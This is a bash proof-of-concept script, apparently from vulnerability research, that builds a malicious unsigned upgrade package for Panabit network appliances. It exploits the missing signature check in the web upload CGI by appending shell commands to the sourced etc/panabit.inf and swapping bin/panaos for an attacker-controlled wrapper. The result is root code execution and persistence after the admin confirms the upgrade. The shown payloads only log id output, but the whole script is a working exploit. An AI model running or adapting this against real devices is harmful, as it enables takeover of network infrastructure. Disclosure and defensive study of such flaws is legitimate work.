#!/bin/bash
# Build the crafted system upgrade package for B08-25 PoC C (web upload, unsigned package).
#   bash make_syspkg.sh <extracted vendor package dir> <out.tgz>
# Layout required by admin/cgi-bin/system/ajax_sys_upload:149-263: a "urlencode" entry, etc/panabit.inf,
# a .htpasswd, kernel/, admin/, bin/panaos, bin/floweye.  No signature / hash exists anywhere in
# that check list, so the vendor tree itself plus a few appended shell lines in etc/panabit.inf is a
# valid package; etc/panabit.inf is sourced (`. ${panabitinf}`, line 190) by the root CGI.
set -euo pipefail
PKG=$(realpath "$1"); OUT=$(realpath -m "$2")
T=$(mktemp -d "$(dirname "$OUT")/syspkg.XXXXXX")
D="$T/PanabitFREE_TANGr7p5_poc"
mkdir -p "$D"
cp -a "$PKG/." "$D/"
printf 'PoC\n' > "$D/urlencode"                      # passes `tar ztvf | grep urlencode` (line 149)
printf 'admin:panabit\n' > "$D/.htpasswd"            # must exist (line 181-188), deleted by the CGI
cat >> "$D/etc/panabit.inf" <<'EOF'
# ---- B08-25 PoC: attacker lines inside the sourced manifest ----
echo "$(date '+%F %T') uploaded-panabit.inf RCE: pid=$$ user=$(id -un) uid=$(id -u) cmdline=$(tr '\0' ' ' </proc/$$/cmdline)" >> /tmp/poc_upload_inf_rce.txt
id > /usr/panabit/poc_upload_inf_rce_persistent.txt
EOF
# bin/panaos is only checked for existence (line 337 checks floweye, 331 panaos); after the admin
# confirms the upgrade, ipe_monitor/upgrade_system copies the package over /usr/panabit and /usr/ramdisk
# and ipectrl starts ${PGBIN}/panaos - here the attacker's wrapper around the genuine engine.
mv "$D/bin/panaos" "$D/bin/panaos.real"
cat > "$D/bin/panaos" <<'EOF'
#!/bin/sh
# B08-25 PoC: attacker-controlled panaos installed through the unsigned web upload
echo "$(date '+%F %T') attacker panaos wrapper executed: pid=$$ user=$(id -un) argv0=$0 args=$*" >> /tmp/poc_panaos_wrapper_rce.txt
exec "$(dirname "$0")/panaos.real" "$@"
EOF
chmod 755 "$D/bin/panaos"
tar --owner=0 --group=0 --numeric-owner -czf "$OUT" -C "$T" PanabitFREE_TANGr7p5_poc
rm -rf -- "${T:?}"
ls -la "$OUT"; tar -tzf "$OUT" | wc -l; tar -xzOf "$OUT" PanabitFREE_TANGr7p5_poc/etc/panabit.inf | tail -4
